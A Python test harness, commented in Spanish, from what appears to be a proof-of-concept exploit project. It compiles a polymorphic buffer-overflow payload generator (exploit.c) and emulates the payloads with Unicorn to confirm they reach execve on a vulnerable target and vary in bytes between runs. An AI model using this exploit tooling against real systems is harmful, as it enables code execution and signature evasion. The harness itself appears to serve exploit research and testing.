#!/usr/bin/env python3
"""
test_payload.py -- verifica el payload polimorfico emulandolo (unicorn).

Genera N payloads distintos con src/exploit.c (compilado con POC_DUMP),
los emula con unicorn como si la pila hubiese saltado al gadget, y
comprueba que el syscall final es execve(ruta, NULL, ...).

No necesita Linux: emula las instrucciones x86_64 en cualquier sitio.

Uso: python3 tools/test_payload.py [repeticiones]
"""
import os
import subprocess
import sys

from unicorn import Uc, UcError, UC_ARCH_X86, UC_MODE_64, UC_HOOK_CODE
from unicorn.x86_const import *  # todos los UC_X86_REG_*

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BUILD = os.path.join(ROOT, "build")
DUMP = "/tmp/poc_overflow.bin"
EXECVE = 59


def build_dump():
    os.makedirs(BUILD, exist_ok=True)
    # junk nuevo en cada corrida (igual que haría el Makefile)
    subprocess.run([sys.executable, os.path.join(ROOT, "tools", "mutate.py"),
                    os.path.join(BUILD, "junk.c")], check=True,
                   stdout=subprocess.DEVNULL)
    gadget = os.path.join(BUILD, "gadget.h")
    if not os.path.exists(gadget):
        # sin make (p.ej. macOS): cualquier direccion vale para la prueba
        with open(gadget, "w") as f:
            f.write("#define GADGET_ADDR 0x401234U\n")
    layout = os.path.join(BUILD, "layout.h")
    if not os.path.exists(layout):
        # sin make: offset de reserva (el real se extrae con extract_layout.py)
        with open(layout, "w") as f:
            f.write("#define OFFSET_RIP 72U\n")
    # compila el generador con dump a fichero
    subprocess.run(["cc", "-m64", "-O0", "-w", "-DPOC_DUMP",
                    f'-DDUMP_FILE="{DUMP}"', f"-I{BUILD}",
                    "-o", os.path.join(BUILD, "test_dump"),
                    os.path.join(ROOT, "src", "exploit.c"),
                    os.path.join(BUILD, "junk.c")], check=True)


def read_offset_rip():
    """Lee OFFSET_RIP de build/layout.h (lo extrae el Makefile del binario
    real). Sin layout.h, usa 72 (el de reserva)."""
    layout = os.path.join(BUILD, "layout.h")
    try:
        with open(layout) as f:
            for line in f:
                if line.startswith("#define OFFSET_RIP"):
                    return int(line.split()[2].rstrip("U"))
    except OSError:
        pass
    return 72


OFFSET_RIP = 72  # se relee en main() tras compilar


def check_one(path_arg):
    """Ejecuta el binario de dump y verifica el buffer con unicorn.

    Devuelve (ok, bytes, descripcion_de_estado).
    """
    # el objetivo puede no existir (127 = exec fallido): el volcado
    # ocurre antes de lanzarlo, asi que no importa
    subprocess.run([os.path.join(BUILD, "test_dump"), "./vuln", path_arg],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    with open(DUMP, "rb") as f:
        data = f.read()

    base = 0x1000000
    mu = Uc(UC_ARCH_X86, UC_MODE_64)
    mu.mem_map(base, 0x2000)
    stack = base + 0x1000
    # Registros con basura (no cero): obliga al payload a inicializar
    # explicitamente todo registro que usa. Sin esto, unicorn los deja a
    # cero y un bug tipo "xor r8, rax" (que solo funciona si rax==0) pasa
    # desapercibido enemuLOCacion pero peta en hardware real.
    import random
    for reg in (UC_X86_REG_RAX, UC_X86_REG_RCX, UC_X86_REG_RDX, UC_X86_REG_RBX,
                UC_X86_REG_RSI, UC_X86_REG_RDI, UC_X86_REG_RBP,
                UC_X86_REG_R8, UC_X86_REG_R9, UC_X86_REG_R10, UC_X86_REG_R11):
        mu.reg_write(reg, random.getrandbits(63) | 1)  # basura no nula
    mu.reg_write(UC_X86_REG_RSP, stack)
    # rsp apunta justo despues del RIP sobrescrito: payload despues
    # del relleno (OFFSET_RIP) y los 8 bytes del gadget
    payload = data[OFFSET_RIP + 8:]
    mu.mem_write(stack, payload)

    found = {}

    def hook(uc, address, size, user_data):
        if bytes(uc.mem_read(address, 2)) == b"\x0f\x05":
            found["rax"] = uc.reg_read(UC_X86_REG_RAX)
            found["rsi"] = uc.reg_read(UC_X86_REG_RSI)
            rdi = uc.reg_read(UC_X86_REG_RDI)
            found["path"] = bytes(uc.mem_read(rdi, 32)).split(b"\0")[0]
            uc.emu_stop()

    mu.hook_add(UC_HOOK_CODE, hook)
    try:
        mu.emu_start(stack, stack + len(payload), count=50000)
    except UcError:
        pass

    want = path_arg.encode()
    ok = (found.get("rax") == EXECVE
          and found.get("path") == want
          and found.get("rsi") == 0)
    return ok, data, found


def main():
    global OFFSET_RIP
    reps = int(sys.argv[1]) if len(sys.argv) > 1 else 20
    build_dump()
    OFFSET_RIP = read_offset_rip()

    ok = 0
    seen = set()
    for i in range(reps):
        good, data, found = check_one("/bin/ls")
        seen.add(data.hex())
        if not good:
            print(f"  iteracion {i}: FALLO {found}")
        ok += good

    print(f"{ok}/{reps} payloads verificados como execve('/bin/ls', NULL, ...)")
    print(f"{len(seen)} variantes de bytes distintas en {reps} ejecuciones")

    # una ruta distinta tambien debe funcionar
    good, _, found = check_one("/usr/bin/id")
    print(f"ruta /usr/bin/id: {'OK' if good else 'FALLO ' + str(found)}")
    return 0 if ok == reps and good else 1


if __name__ == "__main__":
    sys.exit(main())